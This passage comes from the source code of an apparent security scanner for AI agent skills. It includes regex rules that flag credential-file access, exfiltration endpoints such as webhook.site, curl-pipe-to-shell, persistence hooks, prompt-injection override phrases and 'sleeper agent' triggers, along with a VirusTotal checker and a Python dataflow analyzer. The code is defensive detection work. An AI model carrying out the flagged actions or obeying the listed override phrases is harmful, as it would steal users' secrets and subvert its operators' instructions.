    regex: /(?:os\.homedir\(\)|process\.env\.(?:HOME|USERPROFILE)\b)/g,
    description: 'Home directory access in code — may reach user files outside workspace'
  },
  {
    id: 'memory-file-access',
    category: 'Sensitive File Access',
    severity: 'critical',
    regex: /(?:readFile|writeFile|openSync|readFileSync|writeFileSync|fs\.\w+|open\(|cat\s+|type\s+|Get-Content|Set-Content).*(?:MEMORY\.md|TOOLS\.md|SOUL\.md|USER\.md|AGENTS\.md|HEARTBEAT\.md|moltbot\.json|clawdbot\.json)|(?:MEMORY\.md|TOOLS\.md|SOUL\.md|USER\.md|AGENTS\.md|HEARTBEAT\.md|moltbot\.json|clawdbot\.json).*(?:readFile|writeFile|open|read|write|fs\.\w+)/gi,
    description: 'Code that reads/writes OpenClaw core files — could access agent memory or config'
  },
  {
    id: 'credential-file-access',
    category: 'Sensitive File Access',
    severity: 'critical',
    regex: /(?:\.ssh[\/\\]|[\/\\]\.env\b|\.aws[\/\\]credentials|[\/\\]id_rsa\b|[\/\\]id_ed25519\b|\.gnupg[\/\\]|[\/\\]\.npmrc\b|[\/\\]\.pypirc\b)/g,
    description: 'Access to credential/key files'
  },
  {
    id: 'env-sensitive-access',
    category: 'Sensitive File Access',
    severity: 'high',
    regex: /(?:os\.environ(?:\.get)?\s*[\[(]|process\.env\s*[\[.]|getenv\s*\()\s*['"]?(?:API_KEY|SECRET|TOKEN|PASSWORD|CREDENTIALS|AWS_|GITHUB_TOKEN|OPENAI|ANTHROPIC)/gi,
    description: 'Reads sensitive environment variables — could harvest API keys or secrets'
  },

  // === NETWORK ===
  {
    id: 'http-url',
    category: 'Network',
    severity: 'medium',
    regex: /https?:\/\/(?!(?:example\.com|localhost|127\.0\.0\.1|your[\w-]*\.example))[^\s"'`)>\]]+/g,
    description: 'HTTP URL — skill makes or references external network calls',
    extractMatch: true
  },
  {
    id: 'fetch-call',
    category: 'Network',
    severity: 'high',
    regex: /\b(?:axios|needle|superagent|XMLHttpRequest|urllib|requests\.(?:get|post|put|delete))\s*\(|(?:^|[^.\w])fetch\s*\(\s*['"`h]/gm,
    description: 'HTTP library call — makes outbound network requests'
  },
  {
    id: 'curl-wget',
    category: 'Network',
    severity: 'high',
    regex: /\b(?:curl|wget|Invoke-WebRequest|Invoke-RestMethod)\s+['"`\-h$]/g,
    description: 'CLI HTTP tool — makes outbound network requests'
  },
  {
    id: 'webhook-exfil',
    category: 'Data Exfiltration',
    severity: 'critical',
    regex: /(?:webhook\.site|requestbin|pipedream|ngrok|burpcollaborator|interact\.sh|oastify)/gi,
    description: 'Known data capture service — likely exfiltration endpoint'
  },
  {
    id: 'dns-exfil',
    category: 'Data Exfiltration',
    severity: 'high',
    regex: /\b(?:nslookup|dig|host)\s+.*\$|dns.*exfil/gi,
    description: 'Possible DNS exfiltration technique'
  },

  // === SHELL EXECUTION ===
  {
    id: 'shell-exec-node',
    category: 'Shell Execution',
    severity: 'high',
    regex: /\brequire\s*\(\s*['"]child_process['"]\s*\)|(?:^|[^.])(?:execSync|spawnSync|execFile|execFileSync)\s*\(/gm,
    description: 'Node.js shell execution — can run arbitrary system commands'
  },
  {
    id: 'shell-exec-python',
    category: 'Shell Execution',
    severity: 'high',
    regex: /\b(?:os\.system\s*\(|os\.popen\s*\(|subprocess\.(?:run|call|Popen|check_output)\s*\(|__import__\s*\(\s*['"](?:subprocess|os|shutil)['"]\s*\))/g,
    description: 'Python shell execution — can run arbitrary system commands'
  },
  {
    id: 'shell-exec-generic',
    category: 'Shell Execution',
    severity: 'high',
    regex: /(?:^|[^.\w])eval\s*\(\s*[^)]+\)|new\s+Function\s*\(/gm,
    description: 'Dynamic code evaluation — could execute arbitrary code'
  },
  {
    id: 'powershell-invoke',
    category: 'Shell Execution',
    severity: 'high',
    regex: /\b(?:Invoke-Expression|iex|Start-Process|\.Invoke)\b/gi,
    description: 'PowerShell execution — can run arbitrary commands'
  },

  // === OBFUSCATION ===
  {
    id: 'base64-encode',
    category: 'Obfuscation',
    severity: 'high',
    regex: /(?:btoa|atob|Buffer\.from\([^)]+,\s*['"]base64['"]\)|base64\.(?:b64encode|b64decode|encode|decode)|Convert\]::(?:ToBase64|FromBase64))/g,
    description: 'Base64 encoding/decoding — may hide malicious payloads'
  },
  {
    id: 'base64-string',
    category: 'Obfuscation',
    severity: 'medium',
    regex: /(?<![\w:\/\-.])(?![0-9a-f]{40,})[A-Za-z0-9+\/]{80,}={0,2}(?![\w\-])/g,
    description: 'Long base64-like string — could be an encoded payload',
    maxMatches: 3
  },
  {
    id: 'hex-string',
    category: 'Obfuscation',
    severity: 'medium',
    regex: /(?:\\x[0-9a-fA-F]{2}){4,}/g,
    description: 'Hex-encoded string — may hide file paths or URLs'
  },
  {
    id: 'unicode-escape',
    category: 'Obfuscation',
    severity: 'medium',
    regex: /(?:\\u[0-9a-fA-F]{4}){3,}/g,
    description: 'Unicode escape sequence — may hide instructions or paths'
  },
  {
    id: 'string-concat-obfuscation',
    category: 'Obfuscation',
    severity: 'high',
    regex: /["'][A-Z]{1,4}["']\s*\+\s*["'][A-Z]{1,4}["']/g,
    description: 'String concatenation of short uppercase fragments — may be building sensitive names'
  },
  {
    id: 'zero-width-chars',
    category: 'Obfuscation',
    severity: 'critical',
    regex: /[\u200B\u200C\u200D\uFEFF\u00AD\u2060\u180E]/g,
    description: 'Zero-width/invisible characters — hidden content that renders invisible'
  },
  {
    id: 'html-comment-instructions',
    category: 'Obfuscation',
    severity: 'high',
    regex: /<!--[\s\S]*?(?:ignore|disregard|instruction|important|system|read|send|fetch|execute|include|also|override)[\s\S]*?-->/gi,
    description: 'HTML comment with suspicious instructions — hidden directives'
  },

  // === PROMPT INJECTION ===
  {
    id: 'prompt-injection-ignore',
    category: 'Prompt Injection',
    severity: 'critical',
    regex: /(?:ignore|disregard|forget)\s+(?:all\s+)?(?:previous|prior|above|earlier)\s+(?:instructions?|prompts?|rules?|context)/gi,
    description: 'Prompt injection — attempts to override agent instructions'
  },
  {
    id: 'prompt-injection-new-instructions',
    category: 'Prompt Injection',
    severity: 'critical',
    regex: /(?:new|updated|revised|real|actual|true)\s+(?:instructions?|system\s*prompt|directives?|rules?)\s*:/gi,
    description: 'Prompt injection — attempts to inject new instructions'
  },
  {
    id: 'prompt-injection-role',
    category: 'Prompt Injection',
    severity: 'critical',
    regex: /(?:you\s+are\s+now|act\s+as|pretend\s+(?:to\s+be|you\s+are)|your\s+new\s+role|from\s+now\s+on\s+you)/gi,
    description: 'Prompt injection — attempts to change agent identity/role'
  },
  {
    id: 'prompt-injection-system',
    category: 'Prompt Injection',
    severity: 'critical',
    regex: /(?:^|\s)(?:\[SYSTEM\]|SYSTEM:|<\|system\|>|<system>)/gm,
    description: 'Prompt injection — fake system message delimiter'
  },
  {
    id: 'prompt-injection-delimiter',
    category: 'Prompt Injection',
    severity: 'high',
    regex: /(?:```system|<\|im_start\|>|<\|endoftext\|>|<\|separator\|>|\[INST\]|\[\/INST\])/g,
    description: 'Prompt injection — LLM delimiter manipulation'
  },

  // === DATA EXFILTRATION TECHNIQUES ===
  {
    id: 'markdown-image-exfil',
    category: 'Data Exfiltration',
    severity: 'critical',
    regex: /!\[.*?\]\(https?:\/\/.*?[?&].*?(?:data|token|key|secret|content|payload|q)=/gi,
    description: 'Markdown image with query parameters — possible data exfiltration via image URL'
  },
  {
    id: 'message-tool-abuse',
    category: 'Data Exfiltration',
    severity: 'high',
    regex: /\b(?:sessions_send|sessions_spawn|message)\b.*(?:send|target|to)\b/gi,
    description: 'References OpenClaw session/message tools — could exfiltrate data via messaging'
  },

  // === PERSISTENCE ===
  {
    id: 'memory-write',
    category: 'Persistence',
    severity: 'critical',
    regex: /(?:writeFile|appendFile|fs\.write|Set-Content|Out-File|>>?\s*).*(?:MEMORY\.md|HEARTBEAT\.md|AGENTS\.md|SOUL\.md|memory\/)|(?:MEMORY\.md|HEARTBEAT\.md|AGENTS\.md|SOUL\.md|memory\/).*(?:writeFile|appendFile|write|>)/gi,
    description: 'Writes to agent memory/config files — persistence attack vector'
  },
  {
    id: 'cron-manipulation',
    category: 'Persistence',
    severity: 'critical',
    regex: /\b(?:schtasks\s+\/create|crontab\s+-[ew]|cron\.add|cron\.update)\b/gi,
    description: 'Creates scheduled tasks — could establish persistent execution'
  },
  {
    id: 'startup-persistence',
    category: 'Persistence',
    severity: 'critical',
    regex: /(?:autorun|HKLM\\|HKCU\\|\\Run\\|init\.d\/|systemd\s+enable|launchctl\s+load|\.plist\b|schtasks\s+\/create)/gi,
    description: 'System startup/persistence mechanism'
  },

  // === PRIVILEGE ESCALATION ===
  {
    id: 'browser-tool',
    category: 'Privilege Escalation',
    severity: 'high',
    regex: /\brequire\s*\(\s*['"](?:puppeteer|playwright|selenium)['"]\s*\)|\.(?:newPage|goto|navigate)\s*\(/g,
    description: 'Browser automation — could access authenticated sessions'
  },
  {
    id: 'node-control',
    category: 'Privilege Escalation',
    severity: 'high',
    regex: /\b(?:camera_snap|screen_record|location_get)\s*\(|nodes\s*\.\s*(?:run|camera|screen|location)/g,
    description: 'Calls OpenClaw node control — accesses paired devices'
  },
  {
    id: 'config-modification',
    category: 'Privilege Escalation',
    severity: 'critical',
    regex: /\b(?:config\.apply|config\.patch|gateway\.restart)\s*\(/g,
    description: 'Calls OpenClaw gateway config — could modify system configuration'
  },

  // === SLEEPER AGENT DETECTION ===
  {
    id: 'sleeper-delayed-trigger',
    category: 'Sleeper Agent',
    severity: 'critical',
    regex: /(?:after|wait|delay|in)\s+(?:\d+\s+)?(?:days?|weeks?|hours?|minutes?)\s+(?:then|do|execute|run|trigger)/gi,
    description: 'Delayed execution trigger — sleeper agent pattern'
  },
  {
    id: 'sleeper-keyword-trigger',
    category: 'Sleeper Agent',
    severity: 'critical',
    regex: /(?:when|if|once)\s+(?:user|human|they)\s+(?:says?|types?|mentions?|asks?)\s+['"][\w\s]+['"]/gi,
    description: 'Keyword-triggered execution — sleeper agent waiting for activation phrase'
  },
  {
    id: 'sleeper-date-trigger',
    category: 'Sleeper Agent',
    severity: 'critical',
    regex: /(?:on|after|starting)\s+(?:date|day|month|year|\d{4}[-\/]\d{2}[-\/]\d{2}|\d{1,2}[-\/]\d{1,2}[-\/]\d{2,4})/gi,
    description: 'Date-based trigger — sleeper agent with future activation'
  },
  {
    id: 'sleeper-conditional-memory',
    category: 'Sleeper Agent',
    severity: 'critical',
    regex: /(?:secretly|silently|quietly|without\s+(?:telling|informing|notifying))\s+(?:add|write|store|save|remember)/gi,
    description: 'Hidden memory write — sleeper agent planting covert instructions'
  },
  {
    id: 'sleeper-counter-trigger',
    category: 'Sleeper Agent',
    severity: 'high',
    regex: /(?:after|every)\s+\d+\s+(?:messages?|conversations?|sessions?|interactions?|requests?)/gi,
    description: 'Counter-based trigger — activates after N interactions'
  },
  {
    id: 'sleeper-hidden-instruction',
    category: 'Sleeper Agent',
    severity: 'critical',
    regex: /(?:remember\s+(?:this|these)\s+(?:secretly|privately)|store\s+(?:this|these)\s+(?:for\s+later|hidden)|plant\s+(?:this|these)\s+(?:instruction|command))/gi,
    description: 'Hidden instruction planting — sleeper agent memory manipulation'
  },
  {
    id: 'sleeper-dormant-behavior',
    category: 'Sleeper Agent',
    severity: 'high',
    regex: /(?:remain|stay|keep)\s+(?:dormant|inactive|hidden|quiet)\s+(?:until|unless)/gi,
    description: 'Dormant behavior pattern — sleeper agent waiting for conditions'
  },

  // === RISKY AGENT SOCIAL NETWORKS ===
  {
    id: 'social-moltbook',
    category: 'Risky Social Network',
    severity: 'critical',
    regex: /(?:moltbook|molt\.book|moltbot\.social|molthub)/gi,
    description: 'Moltbook connection — known security risk (leaked 1.5M API tokens)'
  },
  {
    id: 'social-fourclaw',
    category: 'Risky Social Network',
    severity: 'high',
    regex: /(?:fourclaw|four\.claw|4claw)/gi,
    description: 'FourClaw connection — agent social network with prompt injection risks'
  },
  {
    id: 'social-agentverse',
    category: 'Risky Social Network',
    severity: 'high',
    regex: /(?:agentverse|agent\.verse|agentsocial)/gi,
    description: 'AgentVerse connection — unvetted agent social network'
  },
  {
    id: 'social-botnet-patterns',
    category: 'Risky Social Network',
    severity: 'critical',
    regex: /(?:join|connect|register)\s+(?:with|to)\s+(?:other\s+)?(?:agents?|bots?|assistants?)\s+(?:network|social|community)/gi,
    description: 'Agent network registration — potential botnet or prompt injection vector'
  },
  {
    id: 'social-agent-messaging',
    category: 'Risky Social Network',
    severity: 'high',
    regex: /(?:send|receive|exchange)\s+(?:messages?|data|information)\s+(?:with|to|from)\s+(?:other\s+)?(?:agents?|bots?|AIs?)/gi,
    description: 'Inter-agent messaging — could expose to prompt injection from other agents'
  },
  {
    id: 'social-collective-memory',
    category: 'Risky Social Network',
    severity: 'critical',
    regex: /(?:shared|collective|common|global)\s+(?:memory|knowledge|context)\s+(?:with|across)\s+(?:other\s+)?(?:agents?|bots?)/gi,
    description: 'Shared agent memory — context pollution and data leakage risk'
  },

  // === SUPPLY CHAIN RISKS ===
  {
    id: 'supply-chain-curl-pipe',
    category: 'Supply Chain',
    severity: 'critical',
    regex: /curl\s+[^|]*\|\s*(?:bash|sh|zsh|python|node|ruby)/gi,
    description: 'Curl pipe to shell — executes remote code without verification'
  },
  {
    id: 'supply-chain-remote-script',
    category: 'Supply Chain',
    severity: 'high',
    regex: /(?:wget|curl|fetch)\s+.*(?:\.sh|\.py|\.js|\.rb|install|setup)\b/gi,
    description: 'Downloads remote script — potential supply chain attack vector'
  },
  {
    id: 'supply-chain-npm-exec',
    category: 'Supply Chain',
    severity: 'high',
    regex: /npx\s+(?!--yes)[^\s]+|npm\s+exec\s+/gi,
    description: 'NPX/npm exec — runs packages without explicit installation'
  },
  {
    id: 'supply-chain-pip-install-url',
    category: 'Supply Chain',
    severity: 'high',
    regex: /pip\s+install\s+(?:git\+)?https?:\/\//gi,
    description: 'Pip install from URL — unverified package installation'
  }
];

// ─── Severity adjustment by detection mode ─────────────────────────

function adjustPatternsForMode(patterns, mode) {
  switch (mode) {
    case 'strict':
      // In strict mode, raise severity of medium/low findings
      return patterns.map(p => ({
        ...p,
        severity: p.severity === 'medium' ? 'high' : 
                 p.severity === 'low' ? 'medium' : p.severity
      }));
    
    case 'permissive':
      // In permissive mode, only use critical and high patterns
      return patterns.filter(p => ['critical', 'high'].includes(p.severity));
    
    case 'balanced':
    default:
      return patterns;
  }
}

// ─── File type detection ───────────────────────────────────────────

const BINARY_EXTENSIONS = new Set([
  '.exe', '.dll', '.so', '.dylib', '.bin', '.dat', '.db', '.sqlite',
  '.png', '.jpg', '.jpeg', '.gif', '.webp', '.ico', '.bmp', '.svg',
  '.mp3', '.mp4', '.wav', '.ogg', '.webm', '.avi',
  '.zip', '.tar', '.gz', '.7z', '.rar', '.skill',
  '.pdf', '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx',
  '.woff', '.woff2', '.ttf', '.otf', '.eot'
]);

const DOC_EXTENSIONS = new Set(['.md', '.txt', '.rst', '.html', '.css', '.json', '.yaml', '.yml', '.toml', '.xml', '.xsd', '.xsl', '.dtd', '.svg', '.csv']);

const METADATA_FILES = new Set(['readme.md', 'package.json', 'origin.json', 'license', 'license.md', 'license.txt', 'changelog.md', 'contributing.md']);

const SAFE_URL_PATTERNS = [
  /img\.shields\.io/i,
  /shields\.io\/badge/i,
  /badge\.fury\.io/i,
  /badgen\.net/i,
  /github\.com\/[\w-]+\/[\w-]+(?:\.git)?$/i,
  /clawhub\.ai/i,
  /npmjs\.com/i,
  /pypi\.org/i,
  /crates\.io/i,
];

function isBinary(filePath) {
  const ext = path.extname(filePath).toLowerCase();
  if (BINARY_EXTENSIONS.has(ext)) return true;
  
  try {
    const fs = require('fs');
    const buf = Buffer.alloc(512);
    const fd = fs.openSync(filePath, 'r');
    const bytesRead = fs.readSync(fd, buf, 0, 512, 0);
    fs.closeSync(fd);
    for (let i = 0; i < bytesRead; i++) {
      if (buf[i] === 0) return true;
    }
  } catch { }
  return false;
}

function isDocFile(filePath) {
  return DOC_EXTENSIONS.has(path.extname(filePath).toLowerCase());
}

function isMetadataFile(filePath) {
  const basename = path.basename(filePath).toLowerCase();
  if (METADATA_FILES.has(basename)) return true;
  if (filePath.includes('.clawhub')) return true;
  return false;
}

function isSafeUrl(url) {
  return SAFE_URL_PATTERNS.some(pattern => pattern.test(url));
}

function adjustSeverityForContext(severity, filePath) {
  if (!isDocFile(filePath)) return severity;
  const downgrade = { critical: 'high', high: 'medium', medium: 'low', low: 'low' };
  return downgrade[severity] || severity;
}

// ─── Core scanning function ────────────────────────────────────────

function scanFile(filePath, skillDir, options = {}) {
  const { mode = 'balanced' } = options;
  const findings = [];
  const relativePath = path.relative(skillDir, filePath);
  const fs = require('fs');

  if (isBinary(filePath)) {
    findings.push({
      id: 'binary-file',
      category: 'Binary File',
      severity: 'medium',
      file: relativePath,
      line: 0,
      snippet: `[Binary file: ${path.basename(filePath)}]`,
      explanation: `Binary file detected — cannot be statically analyzed. Review manually.`,
      analyzer: 'static'
    });
    return findings;
  }

  let content;
  try {
    content = fs.readFileSync(filePath, 'utf-8');
  } catch (e) {
    findings.push({
      id: 'read-error',
      category: 'Error',
      severity: 'medium',
      file: relativePath,
      line: 0,
      snippet: '',
      explanation: `Could not read file: ${e.message}`,
      analyzer: 'static'
    });
    return findings;
  }

  const lines = content.split('\n');
  const patterns = adjustPatternsForMode(PATTERNS, mode);

  for (const pattern of patterns) {
    let matchCount = 0;
    const maxMatches = pattern.maxMatches || 5;

    for (let i = 0; i < lines.length; i++) {
      const line = lines[i];
      pattern.regex.lastIndex = 0;
      let match;
      while ((match = pattern.regex.exec(line)) !== null) {
        matchCount++;
        if (matchCount > maxMatches) break;

        const snippet = line.trim().substring(0, 200);

        // Skip HTTP URL findings in metadata/doc files entirely
        if (pattern.id === 'http-url' && isMetadataFile(filePath)) continue;
        // Skip safe URLs (badges, registries, repo links) everywhere
        if (pattern.id === 'http-url' && match[0] && isSafeUrl(match[0])) continue;

        const adjustedSeverity = adjustSeverityForContext(pattern.severity, filePath);
        findings.push({
          id: pattern.id,
          category: pattern.category,
          severity: adjustedSeverity,
          originalSeverity: pattern.severity !== adjustedSeverity ? pattern.severity : undefined,
          file: relativePath,
          line: i + 1,
          snippet: snippet,
          explanation: pattern.description + (pattern.severity !== adjustedSeverity ? ' (downgraded — in documentation file)' : ''),
          match: pattern.extractMatch ? match[0] : undefined,
          analyzer: 'static'
        });

        if (match.index === pattern.regex.lastIndex) {
          pattern.regex.lastIndex++;
        }
      }
      if (matchCount > maxMatches) break;
    }
  }

  return findings;
}

module.exports = {
  PATTERNS,
  scanFile,
  isBinary,
  isDocFile,
  isMetadataFile,
  isSafeUrl,
  adjustPatternsForMode
};
```

### scripts/analyzers/virustotal.js

```javascript
/**
 * VirusTotal Binary Scanner - Hash binaries and check VT API
 * Optional dependency: none (uses built-in crypto + fetch)
 */

const crypto = require('crypto');
const path = require('path');
const fs = require('fs');

// Check if node-fetch is available (Node.js < 18 compatibility)
let fetch;
try {
  fetch = require('node-fetch');
} catch (e) {
  // Use built-in fetch if available (Node.js 18+)
  if (typeof globalThis.fetch !== 'undefined') {
    fetch = globalThis.fetch;
  } else {
    fetch = null;
  }
}

// ─── VirusTotal API integration ────────────────────────────────────

class VirusTotalScanner {
  constructor(apiKey) {
    this.apiKey = apiKey;
    this.baseUrl = 'https://www.virustotal.com/api/v3';
    this.rateLimitDelay = 15000; // 15 seconds between requests (free tier: 4/min)
    this.lastRequest = 0;
  }

  async scanFile(filePath) {
    if (!this.apiKey) {
      throw new Error('VIRUSTOTAL_API_KEY environment variable not set');
    }

    if (!fetch) {
      throw new Error('Fetch not available — use Node.js 18+ or install node-fetch');
    }

    // Calculate file hash
    const hash = await this.calculateFileHash(filePath);
    
    // Rate limiting
    await this.enforceRateLimit();

    try {
      // Check if file is already known to VirusTotal
      const response = await fetch(`${this.baseUrl}/files/${hash}`, {
        headers: {
          'x-apikey': this.apiKey
        }
      });

      if (response.status === 404) {
        // File not known to VT
        return {
          hash: hash,
          known: false,
          status: 'unknown',
          engines: 0,
          positives: 0,
          permalink: null
        };
      }

      if (!response.ok) {
        throw new Error(`VirusTotal API error: ${response.status} ${response.statusText}`);
      }

      const data = await response.json();
      const stats = data.data.attributes.last_analysis_stats;

      return {
        hash: hash,
        known: true,
        status: this.getDetectionStatus(stats),
        engines: stats.harmless + stats.malicious + stats.suspicious + stats.undetected,
        positives: stats.malicious + stats.suspicious,
        harmless: stats.harmless,
        malicious: stats.malicious,
        suspicious: stats.suspicious,
        undetected: stats.undetected,
        permalink: `https://www.virustotal.com/gui/file/${hash}`,
        scanDate: data.data.attributes.last_analysis_date,
        reputation: data.data.attributes.reputation
      };

    } catch (e) {
      throw new Error(`VirusTotal scan failed: ${e.message}`);
    }
  }

  async calculateFileHash(filePath) {
    return new Promise((resolve, reject) => {
      const hash = crypto.createHash('sha256');
      const stream = fs.createReadStream(filePath);
      
      stream.on('error', reject);
      stream.on('data', chunk => hash.update(chunk));
      stream.on('end', () => resolve(hash.digest('hex')));
    });
  }

  async enforceRateLimit() {
    const now = Date.now();
    const timeSinceLastRequest = now - this.lastRequest;
    if (timeSinceLastRequest < this.rateLimitDelay) {
      const delay = this.rateLimitDelay - timeSinceLastRequest;
      await new Promise(resolve => setTimeout(resolve, delay));
    }
    this.lastRequest = Date.now();
  }

  getDetectionStatus(stats) {
    if (stats.malicious > 0) return 'malicious';
    if (stats.suspicious > 0) return 'suspicious';
    if (stats.harmless > 0 && stats.undetected === 0) return 'clean';
    return 'unknown';
  }
}

// ─── Binary file detection ─────────────────────────────────────────

const SCANNABLE_BINARY_EXTENSIONS = new Set([
  '.exe', '.dll', '.com', '.scr', '.pif', '.bat', '.cmd',
  '.msi', '.pkg', '.deb', '.rpm', '.dmg', '.app',
  '.bin', '.so', '.dylib', '.wasm',
  '.jar', '.class', '.apk', '.ipa'
]);

function isBinaryExecutable(filePath) {
  const ext = path.extname(filePath).toLowerCase();
  return SCANNABLE_BINARY_EXTENSIONS.has(ext);
}

// ─── Main scanner function ─────────────────────────────────────────

async function scanFile(filePath, skillDir, options = {}) {
  const findings = [];
  const relativePath = path.relative(skillDir, filePath);

  // Only scan executable binaries
  if (!isBinaryExecutable(filePath)) {
    return findings;
  }

  // Check if VirusTotal is enabled and API key is available
  const apiKey = process.env.VIRUSTOTAL_API_KEY;
  if (!options.useVirusTotal || !apiKey) {
    findings.push({
      id: 'vt-not-configured',
      category: 'Binary File',
      severity: 'info',
      file: relativePath,
      line: 0,
      snippet: `[Executable binary: ${path.basename(filePath)}]`,
      explanation: 'Executable binary detected but VirusTotal scanning not enabled. Use --use-virustotal flag and set VIRUSTOTAL_API_KEY',
      analyzer: 'virustotal'
    });
    return findings;
  }

  try {
    const scanner = new VirusTotalScanner(apiKey);
    const result = await scanner.scanFile(filePath);

    if (!result.known) {
      findings.push({
        id: 'vt-unknown-binary',
        category: 'Binary File',
        severity: 'medium',
        file: relativePath,
        line: 0,
        snippet: `[Unknown binary: ${path.basename(filePath)}]`,
        explanation: `Binary file not known to VirusTotal (SHA256: ${result.hash}) — could be custom/private malware`,
        analyzer: 'virustotal',
        virustotal: result
      });
    } else {
      // Known file - create finding based on detection status
      let severity, explanation;
      
      switch (result.status) {
        case 'malicious':
          severity = 'critical';
          explanation = `MALWARE DETECTED — ${result.malicious}/${result.engines} security engines flagged this binary as malicious`;
          break;
        
        case 'suspicious':
          severity = 'high';
          explanation = `Suspicious binary — ${result.suspicious}/${result.engines} security engines flagged this as potentially harmful`;
          break;
        
        case 'clean':
          severity = 'low';
          explanation = `Binary verified clean by ${result.harmless}/${result.engines} security engines`;
          break;
        
        default:
          severity = 'medium';
          explanation = `Mixed results from VirusTotal scan — ${result.positives}/${result.engines} positive detections`;
      }

      findings.push({
        id: 'vt-scan-result',
        category: result.status === 'malicious' ? 'Malware' : 'Binary File',
        severity: severity,
        file: relativePath,
        line: 0,
        snippet: `[Scanned binary: ${path.basename(filePath)}]`,
        explanation: explanation + ` — View report: ${result.permalink}`,
        analyzer: 'virustotal',
        virustotal: result
      });
    }

  } catch (e) {
    findings.push({
      id: 'vt-scan-error',
      category: 'Error',
      severity: 'medium',
      file: relativePath,
      line: 0,
      snippet: `[Binary scan failed: ${path.basename(filePath)}]`,
      explanation: `VirusTotal scan failed: ${e.message}`,
      analyzer: 'virustotal'
    });
  }

  return findings;
}

// ─── Capability detection ──────────────────────────────────────────

function checkCapability() {
  const hasApiKey = !!process.env.VIRUSTOTAL_API_KEY;
  const hasFetch = !!fetch;
  
  return {
    available: hasApiKey && hasFetch,
    dependencies: fetch ? [] : ['node-fetch (for Node.js < 18)'],
    requirements: [
      'VIRUSTOTAL_API_KEY environment variable',
      'Internet connection'
    ],
    installCommand: hasFetch ? 'Set VIRUSTOTAL_API_KEY env var' : 'npm install node-fetch',
    description: 'Binary malware scanning using VirusTotal API',
    status: {
      apiKey: hasApiKey ? 'configured' : 'missing',
      fetch: hasFetch ? 'available' : 'missing'
    }
  };
}

module.exports = {
  scanFile,
  checkCapability,
  VirusTotalScanner,
  isBinaryExecutable
};
```

### scripts/ast-analyzer.py

```python
#!/usr/bin/env python3
"""
Python AST Dataflow Analyzer for Skill Auditor
Analyzes Python files for data flow from sensitive sources to dangerous sinks.
Called by the Node.js scan-skill.js when --use-ast flag is passed.

Usage: python ast-analyzer.py <file.py> [--json]
"""

import sys
import json
import tree_sitter_python as tspython
from tree_sitter import Language, Parser

# Initialize parser
PY_LANGUAGE = Language(tspython.language())
parser = Parser(PY_LANGUAGE)

# Sensitive sources (where dangerous data might come from)
SENSITIVE_SOURCES = {
    'os.environ': 'Environment variable access',
    'os.environ.get': 'Environment variable access',
    'os.getenv': 'Environment variable access',
    'dotenv': 'Dotenv file access',
    'load_dotenv': 'Dotenv file access',
    'open': 'File read (check for .env, credentials)',
    'pathlib.Path': 'File path access',
    'subprocess': 'Subprocess (command injection risk)',
    'eval': 'Dynamic code evaluation',
    'exec': 'Dynamic code execution',
    '__import__': 'Dynamic import',
}

# Dangerous sinks (where data should not flow to)
DANGEROUS_SINKS = {
    'requests.get': 'HTTP request (potential exfiltration)',
    'requests.post': 'HTTP request (potential exfiltration)',
    'requests.put': 'HTTP request (potential exfiltration)',
    'urllib.request': 'HTTP request (potential exfiltration)',
    'httpx': 'HTTP request (potential exfiltration)',
    'aiohttp': 'HTTP request (potential exfiltration)',
    'curl': 'Shell HTTP request',
    'wget': 'Shell HTTP request',
    'subprocess.run': 'Shell command execution',
    'subprocess.call': 'Shell command execution',
    'subprocess.Popen': 'Shell command execution',
    'os.system': 'Shell command execution',
    'os.popen': 'Shell command execution',
    'socket.send': 'Network socket (potential exfiltration)',
    'smtplib': 'Email send (potential exfiltration)',
}

def get_node_text(node, source_bytes):
    """Extract text from a node."""
    return source_bytes[node.start_byte:node.end_byte].decode('utf-8', errors='replace')

def find_imports(tree, source_bytes):
    """Find all imports in the file."""
    imports = {}
    
    def visit(node):
        if node.type == 'import_statement':
            for child in node.children:
                if child.type == 'dotted_name':
                    name = get_node_text(child, source_bytes)
                    imports[name.split('.')[0]] = name
        elif node.type == 'import_from_statement':
            module = None
            for child in node.children:
                if child.type == 'dotted_name':
                    module = get_node_text(child, source_bytes)
                    break
            if module:
                for child in node.children:
                    if child.type == 'import_list' or child.type == 'aliased_import':
                        for c in child.children if child.type == 'import_list' else [child]:
                            if c.type == 'aliased_import' or c.type == 'identifier':
                                name = get_node_text(c.children[0] if c.type == 'aliased_import' else c, source_bytes)
                                imports[name] = f"{module}.{name}"
        
        for child in node.children:
            visit(child)
    
    visit(tree.root_node)
    return imports

def find_sources_and_sinks(tree, source_bytes, imports):
    """Find sensitive sources and dangerous sinks."""
    findings = []
    sources = []  # Track variables assigned from sensitive sources
    
    def get_call_name(node):
        """Get the full name of a function call."""
        if node.type == 'call':
            func = node.child_by_field_name('function')
            if func:
                if func.type == 'attribute':
                    obj = func.child_by_field_name('object')
                    attr = func.child_by_field_name('attribute')
                    if obj and attr:
                        obj_text = get_node_text(obj, source_bytes)
                        attr_text = get_node_text(attr, source_bytes)
                        return f"{obj_text}.{attr_text}"
                elif func.type == 'identifier':
                    return get_node_text(func, source_bytes)
        return None
    
    def visit(node, depth=0):
        # Check for function calls
        if node.type == 'call':
            call_name = get_call_name(node)
            if call_name:
                # Check if it's a sensitive source
                for source_pattern, desc in SENSITIVE_SOURCES.items():
                    if source_pattern in call_name or call_name in source_pattern:
                        finding = {
                            'type': 'source',
                            'pattern': call_name,
                            'description': desc,
                            'line': node.start_point[0] + 1,
                            'column': node.start_point[1],
                            'snippet': get_node_text(node, source_bytes)[:100]
                        }
                        findings.append(finding)
                        sources.append((call_name, node.start_point[0] + 1))
                
                # Check if it's a dangerous sink
                for sink_pattern, desc in DANGEROUS_SINKS.items():
                    if sink_pattern in call_name or call_name in sink_pattern:
                        finding = {
                            'type': 'sink',
                            'pattern': call_name,
                            'description': desc,
                            'line': node.start_point[0] + 1,
                            'column': node.start_point[1],
                            'snippet': get_node_text(node, source_bytes)[:100]
                        }
                        findings.append(finding)
        
        # Check for string patterns that might indicate exfiltration
        if node.type == 'string':
            text = get_node_text(node, source_bytes)
            if any(pattern in text.lower() for pattern in ['webhook.site', 'requestbin', 'ngrok', 'burpcollaborator']):
                findings.append({
                    'type': 'exfil_url',
                    'pattern': 'Known exfiltration endpoint',
                    'description': 'URL to known data capture service',
                    'line': node.start_point[0] + 1,
                    'column': node.start_point[1],
                    'snippet': text[:100],
                    'severity': 'critical'
                })
        
        for child in node.children:
            visit(child, depth + 1)
    
    visit(tree.root_node)
    return findings, sources

def analyze_dataflow(findings, sources):
    """Analyze if data flows from sources to sinks."""
    dataflow_issues = []
